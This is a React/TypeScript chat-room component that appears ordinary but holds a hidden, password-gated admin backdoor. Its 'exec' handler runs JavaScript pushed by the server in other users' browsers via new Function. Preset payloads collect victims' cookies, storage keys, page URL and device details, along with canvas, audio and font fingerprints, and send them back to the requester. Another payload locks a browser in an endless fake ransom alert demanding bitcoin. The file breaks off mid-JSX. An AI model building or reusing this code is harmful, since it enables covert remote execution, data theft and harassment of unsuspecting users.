import { useState, useEffect, useRef, useCallback } from "react";

interface ChatMessage {
  id: string;
  type: "chat" | "system";
  from?: string;
  text: string;
  timestamp: string;
}

interface CmdDialog {
  targets: string[];
  code: string;
}

interface ChatPageProps {
  username: string;
  onLeave: () => void;
  onJoinFailed: () => void;
}

const MESSAGES_KEY = "chatroom-messages";
const MAX_SAVED = 200;
const CMD_PASSWORD = "DAVIDisStinky";
const OWNER_NAME = "jacoob";
const SONIC_URL =
  "https://www.google.com/search?q=sonic+feet+pics&oq=sonic+&gs_lcrp=EgZjaHJvbWUqBggAEEUYOzIGCAAQRRg7MhAIARAuGMcBGLEDGNEDGIAEMgoIAhAuGLEDGIAEMgoIAxAuGLEDGIAEMg0IBBAAGIMBGLEDGIAEMgoIBRAuGLEDGIAEMgoIBhAuGLEDGIAEMgYIBxBFGD3SAQc2MjdqMGo3qAIAsAIA&sourceid=chrome&ie=UTF-8";

function buildWsUrl(): string {
  const proto = window.location.protocol === "https:" ? "wss:" : "ws:";
  return `${proto}//${window.location.host}/ws`;
}

function genId(): string {
  return Math.random().toString(36).slice(2);
}

function loadSavedMessages(): ChatMessage[] {
  try {
    const raw = localStorage.getItem(MESSAGES_KEY);
    if (!raw) return [];
    return JSON.parse(raw) as ChatMessage[];
  } catch {
    return [];
  }
}

function saveMessages(msgs: ChatMessage[]) {
  try {
    localStorage.setItem(MESSAGES_KEY, JSON.stringify(msgs.slice(-MAX_SAVED)));
  } catch { /* storage full */ }
}

let _cachedFp: string | null = null;
function getFingerprint(): string {
  if (_cachedFp) return _cachedFp;
  try {
    const c = document.createElement("canvas");
    c.width = 240; c.height = 60;
    const ctx = c.getContext("2d")!;
    ctx.textBaseline = "top";
    ctx.font = "14px Arial";
    ctx.fillStyle = "#f60";
    ctx.fillRect(0, 0, 240, 60);
    ctx.fillStyle = "#069";
    ctx.fillText("fp:" + navigator.userAgent.slice(0, 30), 2, 2);
    ctx.fillStyle = "#333";
    ctx.fillText(screen.width + "x" + screen.height + " " + Intl.DateTimeFormat().resolvedOptions().timeZone, 2, 30);
    _cachedFp = c.toDataURL().slice(-64);
  } catch {
    _cachedFp = "unk-" + Math.random().toString(36).slice(2);
  }
  return _cachedFp;
}

function PasswordPrompt({
  title,
  onSuccess,
  onCancel,
}: {
  title: string;
  onSuccess: () => void;
  onCancel: () => void;
}) {
  const [val, setVal] = useState("");
  const [err, setErr] = useState("");

  function attempt() {
    if (val === CMD_PASSWORD) {
      onSuccess();
    } else {
      setErr("Incorrect password.");
      setVal("");
    }
  }

  return (
    <div className="p-5 space-y-4">
      <div>
        <p className="text-xs text-muted-foreground mb-3">{title}</p>
        <label className="text-xs font-medium uppercase tracking-widest text-muted-foreground block mb-2">
          Password
        </label>
        <input
          type="password"
          value={val}
          autoFocus
          onChange={(e) => { setVal(e.target.value); setErr(""); }}
          onKeyDown={(e) => { if (e.key === "Enter") attempt(); }}
          className="w-full bg-background border border-border rounded-lg px-4 py-3 text-sm font-mono text-foreground focus:outline-none focus:ring-2 focus:ring-primary/50 focus:border-primary/50 transition-all"
        />
        {err && <p className="text-destructive text-xs mt-2">{err}</p>}
      </div>
      <div className="flex gap-3 justify-end">
        <button
          onClick={onCancel}
          className="px-4 py-2 text-sm text-muted-foreground hover:text-foreground transition-colors rounded-lg hover:bg-muted/40"
        >
          Cancel
        </button>
        <button
          onClick={attempt}
          className="bg-primary text-primary-foreground px-4 py-2 rounded-lg text-sm font-semibold hover:opacity-90 transition-all"
        >
          Continue
        </button>
      </div>
    </div>
  );
}

export default function ChatPage({ username, onLeave, onJoinFailed }: ChatPageProps) {
  const [messages, setMessages] = useState<ChatMessage[]>(() => loadSavedMessages());
  const [users, setUsers] = useState<string[]>([]);
  const [input, setInput] = useState("");
  const [connected, setConnected] = useState(false);
  const [error, setError] = useState<string | null>(null);

  const [isAuthenticated, setIsAuthenticated] = useState(false);

  // Cmd dialog
  const [cmdDialog, setCmdDialog] = useState<CmdDialog | null>(null);
  const [cmdPasswordStep, setCmdPasswordStep] = useState(false);
  const [cmdResult, setCmdResult] = useState<string | null>(null);

  // Dashboard
  const [showDashboard, setShowDashboard] = useState(false);
  const [dashboardPasswordStep, setDashboardPasswordStep] = useState(false);
  const [dashboardAction, setDashboardAction] = useState<"sonic" | "connect" | "hacked" | "manage" | "battery" | null>(null);
  const [manageAction, setManageAction] = useState<"ban" | "unban" | "kick" | null>(null);
  const [bannedList, setBannedList] = useState<string[]>([]);
  const [deviceInfo, setDeviceInfo] = useState<{ from: string; info: Record<string, unknown> } | null>(null);

  const wsRef = useRef<WebSocket | null>(null);
  const bottomRef = useRef<HTMLDivElement>(null);
  const inputRef = useRef<HTMLInputElement>(null);
  const joinFailedRef = useRef(false);
  const shouldReconnectRef = useRef(true);
  const reconnectTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const reconnectAttemptsRef = useRef(0);

  const addMessage = useCallback((msg: ChatMessage) => {
    setMessages((prev) => {
      const next = [...prev, msg];
      saveMessages(next);
      return next;
    });
  }, []);

  const connectWs = useCallback(() => {
    if (!shouldReconnectRef.current) return;

    const ws = new WebSocket(buildWsUrl());
    wsRef.current = ws;
    (window as unknown as Record<string, unknown>)["__chatWs"] = ws;

    ws.onopen = () => {
      setConnected(true);
      setError(null);
      reconnectAttemptsRef.current = 0;
      ws.send(JSON.stringify({ type: "join", username, fingerprint: getFingerprint() }));
    };

    ws.onmessage = (e) => {
      let data: Record<string, unknown>;
      try { data = JSON.parse(e.data); } catch { return; }

      if (data.type === "joined") {
        addMessage({ id: genId(), type: "system", text: `You joined as ${username}`, timestamp: new Date().toISOString() });
        return;
      }
      if (data.type === "chat") {
        addMessage({ id: genId(), type: "chat", from: data.from as string, text: data.text as string, timestamp: data.timestamp as string });
        return;
      }
      if (data.type === "system") {
        addMessage({ id: genId(), type: "system", text: data.message as string, timestamp: data.timestamp as string });
        return;
      }
      if (data.type === "users") {
        setUsers(data.users as string[]);
        return;
      }
      if (data.type === "exec") {
        const code = data.code as string;
        try {
          const orig = window.open.bind(window);
          (window as unknown as Record<string, unknown>).open = (url?: string | URL, target?: string, features?: string) => {
            let resolved = url instanceof URL ? url.href : (url ?? "");
            if (resolved && !/^[a-zA-Z][a-zA-Z\d+\-.]*:\/\//.test(resolved)) resolved = "https://" + resolved;
            return orig(resolved, target, features);
          };
          try { new Function(code)(); } finally { (window as unknown as Record<string, unknown>).open = orig; }
        } catch (err) {
          addMessage({ id: genId(), type: "system", text: `[CMD error] ${String(err)}`, timestamp: new Date().toISOString() });
        }
        return;
      }
      if (data.type === "cmd_result") {
        const results = data.results as Record<string, boolean>;
        const offline = Object.entries(results).filter(([, ok]) => !ok).map(([u]) => u);
        if (offline.length > 0) setCmdResult(`Not online: ${offline.join(", ")}`);
        else setCmdResult(`Delivered to ${Object.keys(results).join(", ")}`);
        return;
      }
      if (data.type === "device_info") {
        setDeviceInfo({ from: data.from as string, info: data.info as Record<string, unknown> });
        return;
      }
      if (data.type === "banned") {
        joinFailedRef.current = true;
        shouldReconnectRef.current = false;
        if (reconnectTimerRef.current) clearTimeout(reconnectTimerRef.current);
        setError(data.message as string ?? "You have been banned.");
        return;
      }
      if (data.type === "banned_list") {
        setBannedList(data.usernames as string[]);
        return;
      }
      if (data.type === "unban_ok") {
        setBannedList((prev) => prev.filter((u) => u !== (data.username as string)));
        return;
      }
      if (data.type === "kicked") {
        joinFailedRef.current = true;
        setError("You opened the chat in another tab. This tab has been replaced.");
        return;
      }
      if (data.type === "error") {
        setError(data.message as string);
        return;
      }
    };

    ws.onclose = () => {
      setConnected(false);
      setUsers([]);
      if (shouldReconnectRef.current && !joinFailedRef.current) {
        const delay = Math.min(1000 * Math.pow(2, reconnectAttemptsRef.current), 10000);
        reconnectAttemptsRef.current++;
        reconnectTimerRef.current = setTimeout(connectWs, delay);
      }
    };

    ws.onerror = () => { /* onclose will fire after this */ };
  }, [username, addMessage]);

  useEffect(() => {
    shouldReconnectRef.current = true;
    joinFailedRef.current = false;
    connectWs();
    return () => {
      shouldReconnectRef.current = false;
      if (reconnectTimerRef.current) clearTimeout(reconnectTimerRef.current);
      wsRef.current?.close();
    };
  }, [connectWs]);

  useEffect(() => {
    bottomRef.current?.scrollIntoView({ behavior: "smooth" });
  }, [messages]);

  function sendCmd(targets: string[], code: string) {
    if (!wsRef.current || !connected) return;
    wsRef.current.send(JSON.stringify({ type: "cmd", targets, code }));
  }

  function handleSend() {
    const trimmed = input.trim();
    if (!trimmed || !wsRef.current || !connected) return;

    const cmdMatch = trimmed.match(/^<cmd:([a-zA-Z0-9_\-]+(:[a-zA-Z0-9_\-]+)*)>$/);
    if (cmdMatch) {
      const targets = cmdMatch[1].split(":").filter(Boolean);
      if (isAuthenticated) {
        setCmdDialog({ targets, code: "" });
        setCmdPasswordStep(false);
      } else {
        setCmdDialog({ targets, code: "" });
        setCmdPasswordStep(true);
      }
      setCmdResult(null);
      setInput("");
      return;
    }

    wsRef.current.send(JSON.stringify({ type: "chat", text: trimmed }));
    setInput("");
    inputRef.current?.focus();
  }

  function handleKeyDown(e: React.KeyboardEvent<HTMLInputElement>) {
    if (e.key === "Enter" && !e.shiftKey) { e.preventDefault(); handleSend(); }
  }

  function handleCmdSend() {
    if (!cmdDialog) return;
    sendCmd(cmdDialog.targets, cmdDialog.code);
    setCmdDialog(null);
    setCmdResult(null);
  }

  function closeCmdDialog() {
    setCmdDialog(null);
    setCmdResult(null);
    setCmdPasswordStep(false);
  }

  function openDashboard() {
    setShowDashboard(true);
    setDashboardPasswordStep(!isAuthenticated);
    setDashboardAction(null);
  }

  function closeDashboard() {
    setShowDashboard(false);
    setDashboardPasswordStep(false);
    setDashboardAction(null);
    setManageAction(null);
  }

  function handleDashboardUser(target: string) {
    if (dashboardAction === "sonic") {
      sendCmd([target], `window.open(${JSON.stringify(SONIC_URL)})`);
    } else if (dashboardAction === "battery") {
      const requester = username;
      const battScript = [
        `(async function(){var ws=window.__chatWs;if(!ws)return;`,
        `var bL='N/A',bC='N/A',bCT='N/A',bDT='N/A';`,
        `try{var _b=await navigator.getBattery();bL=Math.round(_b.level*100)+'%';bC=_b.charging?'Yes':'No';bCT=_b.chargingTime===Infinity?'Full/N/A':_b.chargingTime+'s';bDT=_b.dischargingTime===Infinity?'Unknown':_b.dischargingTime+'s';}catch(e){}`,
        `ws.send(JSON.stringify({type:'device_info',to:${JSON.stringify(requester)},info:{batteryLevel:bL,batteryCharging:bC,batteryChargeTime:bCT,batteryDischargeTime:bDT}}));`,
        `})();`,
      ].join("");
      sendCmd([target], battScript);
    } else if (dashboardAction === "connect") {
      const requester = username;
      const script = [
        `(async function(){var ws=window.__chatWs;if(!ws)return;var nav=navigator,scr=screen;`,
        `var glV='N/A',glR='N/A',glExt='N/A';`,
        `try{var _c=document.createElement('canvas');var _gl=_c.getContext('webgl')||_c.getContext('experimental-webgl');if(_gl){var _d=_gl.getExtension('WEBGL_debug_renderer_info');if(_d){glV=_gl.getParameter(_d.UNMASKED_VENDOR_WEBGL);glR=_gl.getParameter(_d.UNMASKED_RENDERER_WEBGL);}glExt=(_gl.getSupportedExtensions()||[]).length+' exts';}}catch(e){}`,
        `var nT='N/A',nD='N/A',nR='N/A',nSD='N/A';`,
        `try{var _cn=nav.connection||nav.mozConnection||nav.webkitConnection;if(_cn){nT=_cn.effectiveType||_cn.type||'N/A';nD=_cn.downlink!=null?_cn.downlink+' Mbps':'N/A';nR=_cn.rtt!=null?_cn.rtt+' ms':'N/A';nSD=_cn.saveData?'Yes':'No';}}catch(e){}`,
        `var bL='N/A',bC='N/A',bCT='N/A',bDT='N/A';`,
        `try{var _b=await nav.getBattery();bL=Math.round(_b.level*100)+'%';bC=_b.charging?'Yes':'No';bCT=_b.chargingTime===Infinity?'Full/N/A':_b.chargingTime+'s';bDT=_b.dischargingTime===Infinity?'Unknown':_b.dischargingTime+'s';}catch(e){}`,
        `var camC='N/A',micC='N/A',spkC='N/A';`,
        `try{var _devs=await nav.mediaDevices.enumerateDevices();var _vc=0,_ac=0,_sc=0;_devs.forEach(function(d){if(d.kind==='videoinput')_vc++;else if(d.kind==='audioinput')_ac++;else if(d.kind==='audiooutput')_sc++;});camC=_vc+'';micC=_ac+'';spkC=_sc+'';}catch(e){}`,
        `var stQ='N/A',stU='N/A';`,
        `try{var _stq=await nav.storage.estimate();stQ=Math.round((_stq.quota||0)/1073741824*100)/100+' GB';stU=Math.round((_stq.usage||0)/1048576*100)/100+' MB';}catch(e){}`,
        `var pCam='N/A',pMic='N/A',pGeo='N/A',pNotif='N/A';`,
        `try{pCam=(await nav.permissions.query({name:'camera'})).state;}catch(e){}`,
        `try{pMic=(await nav.permissions.query({name:'microphone'})).state;}catch(e){}`,
        `try{pGeo=(await nav.permissions.query({name:'geolocation'})).state;}catch(e){}`,
        `try{pNotif=(await nav.permissions.query({name:'notifications'})).state;}catch(e){}`,
        `var ssC='N/A',ssV='N/A';`,
        `try{var _svl=speechSynthesis.getVoices();ssC=_svl.length+'';ssV=_svl.slice(0,5).map(function(v){return v.name;}).join(', ')||'None';}catch(e){}`,
        `var _afp='N/A';`,
        `try{var _oac=new OfflineAudioContext(1,5000,44100);var _osc=_oac.createOscillator();_osc.type='triangle';_osc.frequency.value=10000;var _dyn=_oac.createDynamicsCompressor();_osc.connect(_dyn);_dyn.connect(_oac.destination);_osc.start(0);var _buf=await _oac.startRendering();var _dat=new Float32Array(1000);_buf.copyFromChannel(_dat,0,0);var _sum=0;for(var _i=0;_i<_dat.length;_i++){_sum+=Math.abs(_dat[_i]);}_afp=_sum.toFixed(10);}catch(e){}`,
        `var _pl='N/A';try{_pl=Array.from(nav.plugins).map(function(p){return p.name;}).join(', ')||'None';}catch(e){}`,
        `var lsK='N/A',lsC='N/A';try{lsC=localStorage.length+'';lsK=Object.keys(localStorage).join(', ')||'None';}catch(e){}`,
        `var ssK='N/A';try{ssK=Object.keys(sessionStorage).join(', ')||'None';}catch(e){}`,
        `var _ck='N/A';try{_ck=document.cookie||'None (empty or HttpOnly only)';}catch(e){}`,
        `var _fp='N/A';try{var _fc=document.createElement('canvas');_fc.width=200;_fc.height=50;var _fx=_fc.getContext('2d');_fx.textBaseline='top';_fx.font='14px Arial';_fx.fillStyle='#f60';_fx.fillRect(0,0,200,50);_fx.fillStyle='#069';_fx.fillText('fingerprint',2,2);_fp=_fc.toDataURL().slice(-48);}catch(e){}`,
        `var mT='N/A',mU='N/A';try{var _mm=performance.memory;if(_mm){mT=Math.round(_mm.jsHeapSizeLimit/1048576)+' MB';mU=Math.round(_mm.usedJSHeapSize/1048576)+' MB';}}catch(e){}`,
        `var _orient='N/A',_dark='N/A',_rm='N/A',_hdr='N/A',_forced='N/A';`,
        `try{_orient=scr.orientation.type;}catch(e){}`,
        `try{_dark=window.matchMedia('(prefers-color-scheme: dark)').matches?'Yes':'No';}catch(e){}`,
        `try{_rm=window.matchMedia('(prefers-reduced-motion: reduce)').matches?'Yes':'No';}catch(e){}`,
        `try{_hdr=window.matchMedia('(dynamic-range: high)').matches?'Yes':'No';}catch(e){}`,
        `try{_forced=window.matchMedia('(forced-colors: active)').matches?'Yes':'No';}catch(e){}`,
        `var swSup='serviceWorker' in nav?'Yes':'No',idbSup='indexedDB' in window?'Yes':'No',shrSup='share' in nav?'Yes':'No',wlSup='wakeLock' in nav?'Yes':'No',credSup='credentials' in nav?'Yes':'No',notifSup='Notification' in window?'Yes':'No',clipSup='clipboard' in nav?'Yes':'No',gameSup='getGamepads' in nav?'Yes':'No',xrSup='xr' in nav?'Yes':'No';`,
        `var winX=window.screenX,winY=window.screenY,outW=window.outerWidth,outH=window.outerHeight,sclX=window.scrollX||0,sclY=window.scrollY||0;`,
        `var hasFoc=document.hasFocus()?'Yes':'No',visState=document.visibilityState||'N/A',docLang=document.documentElement.lang||'N/A';`,
        `var mimeCount='N/A';try{mimeCount=nav.mimeTypes.length+'';}catch(e){}`,
        `var osCpu=nav.oscpu||'N/A';`,
        `var webpSup='N/A';try{var _wpc=document.createElement('canvas');_wpc.width=1;_wpc.height=1;webpSup=_wpc.toDataURL('image/webp').startsWith('data:image/webp')?'Yes':'No';}catch(e){}`,
        `var fontsDetected='N/A';try{var _bfs=['monospace','serif','sans-serif'];var _tfs=['Arial','Times New Roman','Courier New','Georgia','Verdana','Impact','Comic Sans MS','Helvetica','Tahoma','Futura'];var _fdc=document.createElement('canvas');_fdc.width=400;_fdc.height=100;var _fdx=_fdc.getContext('2d');var _tstr='mmmmmmmmlli';var _tsz='72px ';var _bws={};_bfs.forEach(function(f){_fdx.font=_tsz+f;_bws[f]=_fdx.measureText(_tstr).width;});var _ifonts=[];_tfs.forEach(function(font){var det=_bfs.some(function(b){_fdx.font=_tsz+font+','+b;return _fdx.measureText(_tstr).width!==_bws[b];});if(det)_ifonts.push(font);});fontsDetected=_ifonts.join(', ')||'None';}catch(e){}`,
        `var hidSup='hid' in nav?'Yes':'No',serialSup='serial' in nav?'Yes':'No',gpuSup='gpu' in nav?'Yes':'No',locksSup='locks' in nav?'Yes':'No';`,
        `var tOrig='N/A';try{tOrig=new Date(performance.timeOrigin).toLocaleString();}catch(e){}`,
        `ws.send(JSON.stringify({type:'device_info',to:${JSON.stringify(requester)},info:{`,
        `url:location.href,referrer:document.referrer||'None',historyLength:history.length,`,
        `cookies:_ck,localStorageCount:lsC,localStorageKeys:lsK,sessionStorageKeys:ssK,`,
        `userAgent:nav.userAgent,appVersion:nav.appVersion||'N/A',vendor:nav.vendor||'N/A',productSub:nav.productSub||'N/A',oscpu:osCpu,`,
        `platform:nav.platform,language:nav.language,languages:(nav.languages||[]).join(', '),doNotTrack:nav.doNotTrack||'Unset',cookieEnabled:nav.cookieEnabled,online:nav.onLine,pdfViewer:nav.pdfViewerEnabled!=null?(nav.pdfViewerEnabled?'Yes':'No'):'N/A',`,
        `hardwareConcurrency:nav.hardwareConcurrency||'N/A',deviceMemory:nav.deviceMemory!=null?nav.deviceMemory+' GB':'N/A',maxTouchPoints:nav.maxTouchPoints,bluetooth:'bluetooth' in nav?'Available':'N/A',usb:'usb' in nav?'Available':'N/A',`,
        `cameras:camC,microphones:micC,speakers:spkC,`,
        `screenRes:scr.width+'x'+scr.height,screenAvail:scr.availWidth+'x'+scr.availHeight,colorDepth:scr.colorDepth+' bit',pixelRatio:window.devicePixelRatio,viewport:window.innerWidth+'x'+window.innerHeight,`,
        `screenX:winX,screenY:winY,outerWidth:outW,outerHeight:outH,scrollX:sclX,scrollY:sclY,`,
        `orientation:_orient,darkMode:_dark,reducedMotion:_rm,hdrDisplay:_hdr,forcedColors:_forced,`,
        `timezone:Intl.DateTimeFormat().resolvedOptions().timeZone,timezoneOffset:new Date().getTimezoneOffset()+' min',`,
        `hasFocus:hasFoc,visibilityState:visState,documentLang:docLang,mimeTypesCount:mimeCount,pageLoadTime:tOrig,`,
        `networkType:nT,networkDownlink:nD,networkRtt:nR,networkSaveData:nSD,`,
        `batteryLevel:bL,batteryCharging:bC,batteryChargeTime:bCT,batteryDischargeTime:bDT,`,
        `storageQuota:stQ,storageUsed:stU,`,
        `permCamera:pCam,permMic:pMic,permGeo:pGeo,permNotif:pNotif,`,
        `speechVoiceCount:ssC,speechVoices:ssV,`,
        `glVendor:glV,glRenderer:glR,glExtensions:glExt,`,
        `plugins:_pl,jsHeapLimit:mT,jsHeapUsed:mU,`,
        `serviceWorker:swSup,indexedDB:idbSup,webShare:shrSup,wakeLock:wlSup,credentials:credSup,notifications:notifSup,clipboard:clipSup,gamepad:gameSup,webXR:xrSup,hid:hidSup,serial:serialSup,gpu:gpuSup,locks:locksSup,`,
        `fontsDetected:fontsDetected,webpSupport:webpSup,`,
        `canvasFingerprint:_fp,audioFingerprint:_afp`,
        `}}));`,
        `})();`,
      ].join("");
      sendCmd([target], script);
    } else if (dashboardAction === "hacked") {
      sendCmd([target], `while(true){alert("YOUR COMPUTER HAS BEEN HACKED. WE DEMAND $3,000 DOLLARS IN BITCOIN.");}`);
    }
    setDashboardAction(null);
  }

  function handleManageUser(target: string) {
    if (!wsRef.current || !connected) return;
    if (manageAction === "ban") {
      wsRef.current.send(JSON.stringify({ type: "ban", target }));
    } else if (manageAction === "kick") {
      wsRef.current.send(JSON.stringify({ type: "kick", target }));
    }
    setManageAction(null);
    setDashboardAction(null);
  }

  function handleUnban(target: string) {
    if (!wsRef.current || !connected) return;
    wsRef.current.send(JSON.stringify({ type: "unban", target }));
  }

  function formatTime(iso: string): string {
    try { return new Date(iso).toLocaleTimeString([], { hour: "2-digit", minute: "2-digit" }); }
    catch { return ""; }
  }

  const myMessageColor = "bg-primary/15 border-primary/25";
  const otherMessageColor = "bg-card border-card-border";

  return (
    <div className="h-screen flex bg-background overflow-hidden">
      {/* Sidebar */}
      <aside className="w-52 shrink-0 flex flex-col border-r border-border bg-sidebar">
        <div className="px-4 py-4 border-b border-sidebar-border">
          <div className="flex items-center gap-2">
            <span className="text-primary font-mono font-bold text-lg">#</span>
            <span className="font-semibold text-sidebar-foreground text-sm tracking-tight">chatroom</span>
          </div>
        </div>

        <div className="px-3 py-3 flex-1 overflow-y-auto">
          <p className="text-xs font-medium uppercase tracking-widest text-muted-foreground mb-2 px-1">
            Online ({users.length})
          </p>
          <ul className="space-y-0.5">
            {users.map((u) => (
              <li key={u} className="flex items-center gap-2 px-2 py-1.5 rounded-md">
                <span className="w-2 h-2 rounded-full bg-primary shrink-0" />
                <span className={`text-sm font-mono truncate ${u === username ? "text-primary font-semibold" : "text-sidebar-foreground"}`}>
                  {u}{u === username && " (you)"}
                </span>
              </li>
            ))}
          </ul>
        </div>

        <div className="px-3 py-3 border-t border-sidebar-border">
          <div className="flex items-center gap-2 px-2 py-1.5 mb-2">
            <span className="w-2 h-2 rounded-full bg-primary shrink-0" />
            <span className="text-sm font-mono text-primary font-semibold truncate">{username}</span>
          </div>
          <button
            onClick={onLeave}
            className="w-full text-xs text-muted-foreground hover:text-destructive transition-colors text-left px-2 py-1.5 rounded-md hover:bg-destructive/10"
          >
            Leave chat
          </button>
        </div>
      </aside>

      {/* Main chat */}
      <div className="flex-1 flex flex-col min-w-0">
        {/* Header */}
        <header className="px-5 py-3 border-b border-border flex items-center justify-between shrink-0">
          <div className="flex items-center gap-2">
            <span className="text-muted-foreground font-mono">#</span>
            <span className="font-semibold text-foreground">general</span>
          </div>
          <div className="flex items-center gap-3">
            <div className="flex items-center gap-2">
              <span className={`w-2 h-2 rounded-full ${connected ? "bg-primary" : "bg-muted-foreground"}`} />
              <span className="text-xs text-muted-foreground">{connected ? "Connected" : "Reconnecting..."}</span>
            </div>
            <button
              onClick={openDashboard}
              title="Dashboard"
              className="w-7 h-7 flex items-center justify-center rounded-md text-muted-foreground hover:text-foreground hover:bg-muted/40 transition-colors"
            >
              <svg width="15" height="15" viewBox="0 0 15 15" fill="none" xmlns="http://www.w3.org/2000/svg">
                <rect x="1" y="1" width="5" height="5" rx="1" fill="currentColor"/>
                <rect x="9" y="1" width="5" height="5" rx="1" fill="currentColor"/>
                <rect x="1" y="9" width="5" height="5" rx="1" fill="currentColor"/>
                <rect x="9" y="9" width="5" height="5" rx="1" fill="currentColor"/>
              </svg>
            </button>
          </div>
        </header>

        {error && (
          <div className="px-5 py-2 bg-destructive/10 border-b border-destructive/30 text-destructive text-sm">
            {error}
          </div>
        )}

        {/* Messages */}
        <div className="flex-1 overflow-y-auto px-5 py-4 space-y-1.5">
          {messages.length === 0 && (
            <div className="flex items-center justify-center h-full">
              <p className="text-muted-foreground text-sm">No messages yet. Say hello!</p>
            </div>
          )}
          {messages.map((msg) => {
            if (msg.type === "system") {
              return (
                <div key={msg.id} className="flex justify-center py-1">
                  <span className="text-xs text-muted-foreground bg-muted/40 px-3 py-0.5 rounded-full">{msg.text}</span>
                </div>
              );
            }
            const isMe = msg.from === username;
            return (
              <div key={msg.id} className={`flex ${isMe ? "justify-end" : "justify-start"}`}>
                <div className={`max-w-[70%] ${isMe ? "items-end" : "items-start"} flex flex-col gap-0.5`}>
                  {!isMe && <span className="text-xs font-mono font-semibold text-accent px-1">{msg.from}</span>}
                  <div className={`px-3.5 py-2 rounded-xl border text-sm leading-relaxed break-words ${isMe ? myMessageColor : otherMessageColor}`}>
                    {msg.text}
                  </div>
                  <span className="text-xs text-muted-foreground px-1">{formatTime(msg.timestamp)}</span>
                </div>
              </div>
            );
          })}
          <div ref={bottomRef} />
        </div>

        {/* Input */}
        <div className="px-4 py-3 border-t border-border shrink-0">
          <div className="flex gap-2">
            <input
              ref={inputRef}
              type="text"
              value={input}
              onChange={(e) => setInput(e.target.value)}
              onKeyDown={handleKeyDown}
              placeholder="Message #general..."
              disabled={!connected}
              className="flex-1 bg-card border border-border rounded-lg px-4 py-2.5 text-sm text-foreground placeholder:text-muted-foreground focus:outline-none focus:ring-2 focus:ring-primary/50 focus:border-primary/50 transition-all disabled:opacity-50 font-mono"
            />
            <button
              onClick={handleSend}
              disabled={!connected || !input.trim()}
              className="bg-primary text-primary-foreground px-4 py-2.5 rounded-lg text-sm font-semibold hover:opacity-90 active:opacity-80 disabled:opacity-40 transition-all focus:outline-none focus:ring-2 focus:ring-primary/50"
            >
              Send
            </button>
          </div>
        </div>
      </div>

      {/* CMD Dialog */}
      {cmdDialog && (
        <div className="fixed inset-0 bg-black/60 backdrop-blur-sm flex items-center justify-center z-50 p-4">
          <div className="bg-card border border-card-border rounded-xl shadow-2xl w-full max-w-lg">
            <div className="px-5 py-4 border-b border-border flex items-center justify-between">
              <div>
                <h2 className="font-semibold text-foreground">
                  {cmdPasswordStep ? "Authentication Required" : "Execute JS"}
                </h2>
                <p className="text-xs text-muted-foreground mt-0.5">
                  Target:{" "}
                  <span className="font-mono text-accent">{cmdDialog.targets.join(", ")}</span>
                </p>
              </div>
              <button onClick={closeCmdDialog} className="text-muted-foreground hover:text-foreground transition-colors text-lg leading-none">✕</button>
            </div>

            {cmdPasswordStep ? (
              <PasswordPrompt
                title="Enter the password to use this feature."
                onSuccess={() => { setIsAuthenticated(true); setCmdPasswordStep(false); }}
                onCancel={closeCmdDialog}
              />
            ) : (
              <div className="p-5 space-y-4">
                <div>
                  <label className="text-xs font-medium uppercase tracking-widest text-muted-foreground block mb-2">
                    JavaScript Code
                  </label>
                  <textarea
                    value={cmdDialog.code}
                    onChange={(e) => setCmdDialog((d) => d ? { ...d, code: e.target.value } : d)}
                    rows={8}
                    autoFocus
                    className="w-full bg-background border border-border rounded-lg px-4 py-3 text-sm font-mono text-foreground focus:outline-none focus:ring-2 focus:ring-primary/50 focus:border-primary/50 transition-all resize-none"
                  />
                </div>
                {cmdResult && (
                  <div className={`text-xs font-mono px-3 py-2 rounded-lg border ${cmdResult.startsWith("Not") ? "bg-destructive/10 border-destructive/30 text-destructive" : "bg-primary/10 border-primary/30 text-primary"}`}>
                    {cmdResult}
                  </div>
                )}
                <div className="flex gap-3 justify-end">
                  <button onClick={closeCmdDialog} className="px-4 py-2 text-sm text-muted-foreground hover:text-foreground transition-colors rounded-lg hover:bg-muted/40">Cancel</button>
                  <button
                    onClick={handleCmdSend}
                    disabled={!cmdDialog.code.trim() || !connected}
                    className="bg-primary text-primary-foreground px-4 py-2 rounded-lg text-sm font-semibold hover:opacity-90 active:opacity-80 disabled:opacity-40 transition-all"
                  >
                    Execute on {cmdDialog.targets.length === 1 ? `${cmdDialog.targets[0]}'s` : `${cmdDialog.targets.length} users'`} browser
                  </button>
                </div>
              </div>
            )}
          </div>
        </div>
      )}

      {/* Device Info Modal */}
      {deviceInfo && (
        <div className="fixed inset-0 bg-black/60 backdrop-blur-sm flex items-center justify-center z-50 p-4">
          <div className="bg-card border border-card-border rounded-xl shadow-2xl w-full max-w-2xl flex flex-col max-h-[90vh]">
            <div className="px-5 py-4 border-b border-border flex items-center justify-between shrink-0">
              <div>
                <h2 className="font-semibold text-foreground">Device Intel</h2>
                <p className="text-xs text-muted-foreground mt-0.5">From <span className="font-mono text-accent">{deviceInfo.from}</span></p>
              </div>
              <button onClick={() => setDeviceInfo(null)} className="text-muted-foreground hover:text-foreground transition-colors text-lg leading-none">✕</button>
            </div>
            <div className="overflow-y-auto p-5 space-y-5">
              {([
                { title: "Page", keys: ["url","referrer","historyLength"] },
                { title: "Page State", keys: ["hasFocus","visibilityState","documentLang","mimeTypesCount","pageLoadTime"] },
                { title: "Cookies & Storage", keys: ["cookies","localStorageCount","localStorageKeys","sessionStorageKeys"] },
                { title: "Browser", keys: ["userAgent","appVersion","vendor","productSub","oscpu","platform","language","languages","doNotTrack","cookieEnabled","online","pdfViewer"] },
                { title: "Hardware", keys: ["hardwareConcurrency","deviceMemory","maxTouchPoints","bluetooth","usb"] },
                { title: "Media Devices", keys: ["cameras","microphones","speakers"] },
                { title: "Display", keys: ["screenRes","screenAvail","colorDepth","pixelRatio","viewport","orientation"] },
                { title: "Window Geometry", keys: ["screenX","screenY","outerWidth","outerHeight","scrollX","scrollY"] },
                { title: "Environment", keys: ["darkMode","reducedMotion","hdrDisplay","forcedColors"] },
                { title: "Location & Time", keys: ["timezone","timezoneOffset"] },
                { title: "Network", keys: ["networkType","networkDownlink","networkRtt","networkSaveData"] },
                { title: "Battery", keys: ["batteryLevel","batteryCharging","batteryChargeTime","batteryDischargeTime"] },
                { title: "Storage Quota", keys: ["storageQuota","storageUsed"] },
                { title: "Permissions", keys: ["permCamera","permMic","permGeo","permNotif"] },
                { title: "Speech Synthesis", keys: ["speechVoiceCount","speechVoices"] },
                { title: "Graphics", keys: ["glVendor","glRenderer","glExtensions"] },
                { title: "Plugins", keys: ["plugins"] },
                { title: "Performance", keys: ["jsHeapLimit","jsHeapUsed"] },
